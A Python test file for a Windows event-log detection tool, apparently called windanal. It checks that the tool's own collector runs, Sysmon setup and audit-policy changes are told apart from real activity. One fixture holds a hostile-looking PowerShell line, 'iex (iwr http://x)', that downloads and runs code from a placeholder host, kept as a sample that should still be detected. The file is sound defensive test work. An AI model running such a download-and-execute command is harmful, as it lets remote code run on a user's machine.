"""windanal.self_activity: windanal's own footprint is recognised and kept out of detections."""

from __future__ import annotations

import json

import pandas as pd
from detect_helpers import BASE, DET, ev, make_ctx, proc, sec

from windanal.detect.baseline import user_activity_events
from windanal.detect.rules import audit_policy_changes, new_services
from windanal.self_activity import load_history, mark_self_activity

SYSMON = "Microsoft-Windows-Sysmon/Operational"
PWSH = r"C:\Program Files\PowerShell\7\pwsh.exe"
REPO = r"C:\Users\alice\windanal"


def sysmon_proc(ts, guid: str, image: str, cmdline: str, parent_guid: str | None = None,
                cwd: str = "C:\\Users\\alice\\", pid: int = 100) -> dict:
    d = {"ProcessGuid": guid, "ProcessId": str(pid), "Image": image, "CommandLine": cmdline, "CurrentDirectory": cwd,
         "User": "H\\alice"}
    if parent_guid:
        d.update({"ParentProcessGuid": parent_guid, "ParentImage": PWSH})
    return ev(ts, SYSMON, "Microsoft-Windows-Sysmon", 1, d)


def flags(ctx) -> list[bool]:
    return ctx.events.sort_values("record_id")["self_activity"].tolist()


def test_collector_process_tree_and_its_script_blocks_are_windanal():
    events = [
        sysmon_proc("2026-12-13T10:00:00Z", "{g1}", PWSH,
                    f'"{PWSH}" -NoProfile -ExecutionPolicy Bypass -File .\\collector\\Invoke-WindanalCollect.ps1 -Days 30',
                    cwd=REPO + "\\"),
        sysmon_proc("2026-12-13T10:00:05Z", "{g2}", r"C:\Windows\System32\wevtutil.exe", "wevtutil gl System",
                    parent_guid="{g1}", pid=200),
        # the user grepping windanal's sources: mentions the script but is not a run of it
        proc("2026-12-13T10:01:00Z", r"C:\Program Files\Git\usr\bin\grep.exe", parent=r"C:\Program Files\Git\bin\bash.exe",
             cmdline='grep -n "Invoke-Expression" collector/Enable-WindanalTelemetry.ps1'),
        ev("2026-12-13T10:00:10Z", "Microsoft-Windows-PowerShell/Operational", "Microsoft-Windows-PowerShell", 4104,
           {"ScriptBlockText": "function Write-WaLog {}", "ScriptBlockId": "a", "Path": REPO + r"\collector\lib\Common.ps1"},
           level=5),
        ev("2026-12-13T10:00:10Z", "Microsoft-Windows-PowerShell/Operational", "Microsoft-Windows-PowerShell", 4104,
           {"ScriptBlockText": "iex (iwr http://x)", "ScriptBlockId": "b", "Path": r"C:\Users\alice\Downloads\x.ps1"},
           level=3),
    ]
    ctx = make_ctx(events)
    mark_self_activity(ctx)
    assert flags(ctx) == [True, True, False, True, False]
    assert ctx.cache["self_activity"]["repo_roots"] == [REPO.lower()]
    assert len(ctx.cache["self_activity"]["collector_runs"]) == 1


def test_telemetry_apply_changes_are_windanal_but_a_later_change_still_fires():
    ctx = make_ctx([sec(DET, 4719, {"SubjectUserName": "alice"}),
                    sec(pd.Timestamp(DET) + pd.Timedelta(hours=3), 4719, {"SubjectUserName": "alice"})])
    ctx.manifest["history"] = {"collections": [],
                               "telemetry": [{"created_utc": (pd.Timestamp(DET) + pd.Timedelta(seconds=40)).isoformat()}]}
    mark_self_activity(ctx)
    assert flags(ctx) == [True, False]
    (f,) = audit_policy_changes(ctx)
    assert f.t_start == pd.Timestamp(DET) + pd.Timedelta(hours=3)
    assert ctx.cache["self_activity"]["telemetry_changes"][0]["audit_policy_changes"] == 1


def test_tools_started_by_powershell_during_a_recorded_run_are_windanal():
    # the collector run in-process from an open shell: no logged root, only the recorded run and its tools
    wevt = r"C:\Windows\System32\wevtutil.exe"
    ctx = make_ctx([proc("2026-12-13T10:01:00Z", wevt, parent=PWSH, cmdline="wevtutil gl System"),
                    proc("2026-12-13T12:00:00Z", wevt, parent=PWSH, cmdline="wevtutil gl System"),
                    proc("2026-12-13T10:01:30Z", r"C:\Windows\System32\auditpol.exe",
                         parent=r"C:\Program Files\Git\bin\bash.exe", cmdline="auditpol /get /category:*")])
    ctx.manifest["history"] = {"collections": [{"start_utc": "2026-12-13T10:00:00Z", "duration_seconds": 180, "pid": 4242}],
                               "telemetry": []}
    mark_self_activity(ctx)
    assert flags(ctx) == [True, False, False]


def test_sysmon_installed_with_windanal_config_is_setup_not_a_new_service():
    cfg = REPO + r"\config\sysmonconfig-export.xml"
    events = [
        sysmon_proc(BASE, "{g1}", PWSH, f'"{PWSH}" -File {REPO}\\collector\\Enable-WindanalTelemetry.ps1 -ShowPlan'),
        ev(DET, "System", "Service Control Manager", 7045,
           {"ServiceName": "Sysmon64", "ImagePath": r"C:\Windows\Sysmon64.exe"}),
        ev(pd.Timestamp(DET) + pd.Timedelta(seconds=1), SYSMON, "Microsoft-Windows-Sysmon", 16,
           {"Configuration": cfg, "ConfigurationFileHash": "x"}),
        ev(DET, "System", "Service Control Manager", 7045,
           {"ServiceName": "Contoso Agent", "ImagePath": r"C:\Users\alice\AppData\Local\agent.exe"}),
    ]
    ctx = make_ctx(events)
    mark_self_activity(ctx)
    assert ctx.cache["self_activity"]["sysmon_setup"]["config"] == cfg
    assert [f.entity for f in new_services(ctx)] == ["Contoso Agent"]


def test_windanal_process_starts_are_not_user_activity():
    events = [sysmon_proc(DET, "{g1}", PWSH, f'"{PWSH}" -File {REPO}\\collector\\Invoke-WindanalCollect.ps1'),
              sysmon_proc(pd.Timestamp(DET) + pd.Timedelta(seconds=2), "{g2}", r"C:\Windows\System32\auditpol.exe",
                          "auditpol /backup /file:x", parent_guid="{g1}", pid=300)]
    ctx = make_ctx(events)
    assert len(user_activity_events(ctx)) == 2
    mark_self_activity(ctx)
    assert user_activity_events(ctx).empty


def test_history_falls_back_to_sibling_runs_and_backups_of_the_same_host(tmp_path):
    out = tmp_path / "output"
    (out / "H_1").mkdir(parents=True)
    (out / "H_1" / "manifest.json").write_text(json.dumps(
        {"collector": {"name": "windanal-collector", "pid": 7}, "host": {"name": "H"},
         "collected_utc": "2026-12-12T10:00:00Z", "duration_seconds": 60}), encoding="utf-8")
    (out / "OTHER_1").mkdir()
    (out / "OTHER_1" / "manifest.json").write_text(json.dumps(
        {"collector": {"name": "windanal-collector"}, "host": {"name": "OTHER"}, "collected_utc": "2026-12-12T11:00:00Z"}),
        encoding="utf-8")
    (out / "telemetry").mkdir()
    (out / "telemetry" / "telemetry-backup-20261212-090000.json").write_text(json.dumps(
        {"tool": "windanal-telemetry", "computer": "H", "createdUtc": "2026-12-12T09:00:00Z"}), encoding="utf-8")
    (out / "H_2").mkdir()
    h = load_history(out / "H_2", {"host": {"name": "H"}})
    assert h["collections"] == [{"start_utc": "2026-12-12T10:00:00Z", "pid": 7, "duration_seconds": 60}]
    assert [t["created_utc"] for t in h["telemetry"]] == ["2026-12-12T09:00:00Z"]
    # a manifest that carries its own history wins; evtx collections never borrow this machine's history
    assert load_history(out / "H_2", {"history": {"collections": [], "telemetry": []}}) == {"collections": [], "telemetry": []}
    assert load_history(out / "H_2", {"host": {"name": "H"}, "mode": {"source": "evtx"}})["collections"] == []
